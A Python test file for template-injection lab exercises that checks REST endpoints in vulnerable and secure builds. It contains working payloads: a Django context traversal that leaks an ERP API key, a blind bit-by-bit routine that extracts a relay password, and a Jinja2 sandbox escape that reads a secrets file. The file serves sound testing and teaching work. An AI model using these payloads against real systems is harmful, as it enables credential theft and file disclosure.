"""REST API labs on the Python image: REST-01 quote notes, REST-04 report fields, REST-05 batch checks and
REST-07 receipt drafts. Legitimate input behaves the same in both builds, the exploit works on the vulnerable
implementation and fails on the secure one."""
from __future__ import annotations

import string

from conftest import TOKEN, run
from payloads import localise

ALPHABET = string.ascii_lowercase + string.digits
ORG = {"name": "Kestrel Ridge Distribution", "legal_name": "Kestrel Ridge Distribution Ltd",
       "address": "Unit 7, Harrowgate Business Park, Leeds LS12 6DP", "support_email": "support@kestrelridge.example",
       "vat_number": "GB 284 6631 09"}

# ---------------------------------------------------------------- REST-01 quote notes (Jinja2)
QUOTE = {"number": "Q-2026-0412", "issue_date": "03 Dec 2026", "valid_until": "02 Jan 2027", "currency": "GBP",
         "subtotal": 710.0, "tax_total": 142.0, "total": 852.0,
         "customer": {"name": "Alder & Finch Engineering", "account_number": "KRD-10053",
                      "address_line1": "63 Albion Street", "city": "Edinburgh", "postcode": "EH24 1DB", "country": "GB"},
         "lines": [{"sku": "KR-1001", "description": "Stretch film 500mm x 300m", "quantity": 50, "unit_price": 14.2,
                    "line_total": 710.0}]}
NOTE_LEGIT = "Delivery from the Leeds hub within five working days."
NOTE_EXPLOIT = "{{4817*2903}}"


def quote(make_worker, mode, notes):
    return run(make_worker("api_quote_notes", mode), "quote.preview", {"quote": QUOTE, "notes": notes, "org": ORG})


def test_rest01_customer_notes_print_in_both_builds(make_worker):
    notes = [{"audience": "customer", "text": NOTE_LEGIT}, {"audience": "internal", "text": "Margin approved by Marcus"}]
    vulnerable, secure = quote(make_worker, "vulnerable", notes), quote(make_worker, "secure", notes)
    assert vulnerable[0] == secure[0] == 200
    assert vulnerable[1]["result"] == secure[1]["result"]
    html = secure[1]["result"]["html"]
    assert NOTE_LEGIT in html and "Q-2026-0412" in html and "Margin approved" not in html


def test_rest01_customer_note_is_template_source_when_vulnerable(make_worker):
    status, body = quote(make_worker, "vulnerable", [{"audience": "customer", "text": NOTE_EXPLOIT}])
    assert status == 200 and "13983751" in body["result"]["html"]
    status, body = quote(make_worker, "vulnerable", [{"audience": "internal", "text": NOTE_EXPLOIT}])
    assert status == 200 and "13983751" not in body["result"]["html"]


def test_rest01_secure_prints_the_note_as_text(make_worker):
    status, body = quote(make_worker, "secure", [{"audience": "customer", "text": NOTE_EXPLOIT}])
    assert status == 200 and NOTE_EXPLOIT in body["result"]["html"] and "13983751" not in body["result"]["html"]


def test_rest01_notes_must_be_objects(make_worker):
    for mode in ("vulnerable", "secure"):
        for notes in ("{{7*7}}", ["{{7*7}}"], [{"audience": "everyone", "text": "x"}], [{"audience": "customer"}]):
            status, body = quote(make_worker, mode, notes)
            assert status == 422 and ("audience" in body["error"] or "list" in body["error"]), (mode, notes)


# ---------------------------------------------------------------- REST-04 report header (Django)
ERP_KEY = "erp-0f1e2d3c4b5a69788796a5b4"
REPORT = {"id": "1", "name": "Aged receivables", "description": "Outstanding invoices by age", "dataset": "invoices",
          "period": "November 2026", "row_count": "184", "generated_at": "03 Dec 2026 09:00", "owner": "Leo Martins"}
HEADER_LEGIT = "<h1>{{ report.name }}</h1><p>{{ org.name }} &middot; {{ report.period }} &middot; {{ report.row_count }} rows</p>"
HEADER_DISCOVER = "{{ org.settings.connectors }}"
HEADER_EXPLOIT = "{{ org.settings.connectors.erp.credentials.api_key }}"


def header(make_worker, mode, template):
    w = make_worker("api_report_fields", mode, {"erp_api_key": ERP_KEY})
    return run(w, "report.render", {"header": template, "report": REPORT})


def test_rest04_legitimate_header_is_identical_in_both_builds(make_worker):
    vulnerable, secure = header(make_worker, "vulnerable", HEADER_LEGIT), header(make_worker, "secure", HEADER_LEGIT)
    assert vulnerable[0] == secure[0] == 200 and vulnerable[1]["result"] == secure[1]["result"]
    assert "Aged receivables" in secure[1]["result"]["header_html"]
    assert "Kestrel Ridge Distribution Ltd" in secure[1]["result"]["header_html"]
    for mode in ("vulnerable", "secure"):
        assert header(make_worker, mode, "{{ org.settings.timezone }}")[1]["result"]["header_html"] == "Europe/London"


def test_rest04_context_objects_disclose_the_erp_key_when_vulnerable(make_worker):
    status, body = header(make_worker, "vulnerable", HEADER_DISCOVER)
    assert status == 200 and "&lt;Connector: SAP S/4HANA Cloud (connected)&gt;" in body["result"]["header_html"]
    status, body = header(make_worker, "vulnerable", "{{ org.settings.connectors.erp.credentials }}")
    assert ERP_KEY in body["result"]["header_html"]
    status, body = header(make_worker, "vulnerable", HEADER_EXPLOIT)
    assert status == 200 and body["result"]["header_html"] == ERP_KEY


def test_rest04_secure_view_model_holds_no_secret(make_worker):
    for template in (HEADER_DISCOVER, HEADER_EXPLOIT, "{{ org.settings }}"):
        status, body = header(make_worker, "secure", template)
        assert status == 200 and ERP_KEY not in body["result"]["header_html"]
        assert "Connector" not in body["result"]["header_html"]
    assert header(make_worker, "secure", "{% if %}")[1]["error"] == "The template could not be rendered."


# ---------------------------------------------------------------- REST-05 deliverability checks (Jinja2, blind)
PASSWORD = "q4n8z1ve"
SAMPLE = {"request": {"number": "PR-2026-0042", "amount": 32000, "currency": "GBP", "department": "Finance",
                      "vendor": "Northgate Audit LLP", "requester": "Grace Ito"},
          "approver": {"full_name": "Priya Raman", "email": "priya.raman@kestrelridge.example"},
          "workflow": {"name": "Purchase request approval", "step": "Finance review"}}
BODY_LEGIT = "Hello {{ approver.full_name }}, {{ request.number }} needs your approval."


def check(w, body):
    status, result = run(w, "notification.check", {"subject": "Approval needed", "body": body, "sample": SAMPLE})
    return status, (result.get("result") or {}).get("deliverable"), result


def batch_worker(make_worker, mode):
    return make_worker("api_batch_notify", mode, {"relay_password": PASSWORD})


def bit_check(index: int, bit: int) -> str:
    """True when bit `bit` of password[index]'s position in ALPHABET is set: 6 checks a character."""
    chars = "".join(c for i, c in enumerate(ALPHABET) if i >> bit & 1)
    return "{%% if tenant.mail_relay.password[%d] in '%s' %%}x{%% endif %%}" % (index, chars)


def extract(w) -> str:
    out = ""
    for index in range(8):
        position = sum(1 << bit for bit in range(6) if check(w, bit_check(index, bit))[1])
        out += ALPHABET[position] if position < len(ALPHABET) else "?"
    return out


def test_rest05_legitimate_message_is_deliverable_in_both_builds(make_worker):
    for mode in ("vulnerable", "secure"):
        status, deliverable, result = check(batch_worker(make_worker, mode), BODY_LEGIT)
        assert status == 200 and deliverable is True and set(result["result"]) == {"deliverable"}
        assert check(batch_worker(make_worker, mode), "{% if false %}x{% endif %}")[1] is False


def test_rest05_relay_password_extracted_with_boolean_checks_when_vulnerable(make_worker):
    assert extract(batch_worker(make_worker, "vulnerable")) == PASSWORD


def test_rest05_secure_context_has_no_relay_password(make_worker):
    w = batch_worker(make_worker, "secure")
    assert len({check(w, bit_check(0, bit))[:2] for bit in range(6)}) == 1
    assert PASSWORD != extract(w)
    assert check(w, "{% if %}")[2]["error"] == "The template could not be rendered."


# ---------------------------------------------------------------- REST-07 receipt drafts (Jinja2)
PAYMENT = {"id": 12, "reference": "KRD-10053/0012", "amount": 4860.0, "currency": "GBP", "method": "BACS",
           "paid_at": "02 Dec 2026 11:20", "invoice_number": "INV-2026-0012",
           "customer": {"name": "Alder & Finch Engineering", "account_number": "KRD-10053",
                        "billing_email": "accounts@alderfinchengineering.example"}}
DRAFT_LEGIT = "<p>Thank you, {{ payment.customer.name }}: {{ payment.amount|money(payment.currency) }} received.</p>"
DRAFT_EXPLOIT = localise(
    "{% for c in ().__class__.__base__.__subclasses__() %}{% if c.__name__ == 'catch_warnings' %}"
    "{{ c()._module.__builtins__['open']('/srv/worker/secrets/node-token').read() }}{% endif %}{% endfor %}")


def receipt(make_worker, mode, template=""):
    return run(make_worker("api_receipt_template", mode), "receipt.render",
               {"payment": PAYMENT, "org": ORG, "template": template})


def test_rest07_published_receipt_and_legitimate_draft_in_both_builds(make_worker):
    for template in ("", DRAFT_LEGIT):
        vulnerable, secure = receipt(make_worker, "vulnerable", template), receipt(make_worker, "secure", template)
        assert vulnerable[0] == secure[0] == 200 and vulnerable[1]["result"] == secure[1]["result"]
    assert "PAYMENT RECEIPT" in receipt(make_worker, "secure")[1]["result"]["html"]
    assert "4,860.00" in receipt(make_worker, "secure", DRAFT_LEGIT)[1]["result"]["html"]


def test_rest07_draft_reads_the_node_token_when_vulnerable(make_worker):
    status, body = receipt(make_worker, "vulnerable", DRAFT_EXPLOIT)
    assert status == 200 and body["result"]["html"].strip() == TOKEN
    status, body = receipt(make_worker, "vulnerable", "{{ lipsum }}")
    assert status == 200 and body["result"]["html"] == ""          # no globals in the receipt environment


def test_rest07_sandbox_refuses_the_draft(make_worker):
    status, body = receipt(make_worker, "secure", DRAFT_EXPLOIT)
    assert status == 422 and body["error"] == "The template could not be rendered." and TOKEN not in str(body)
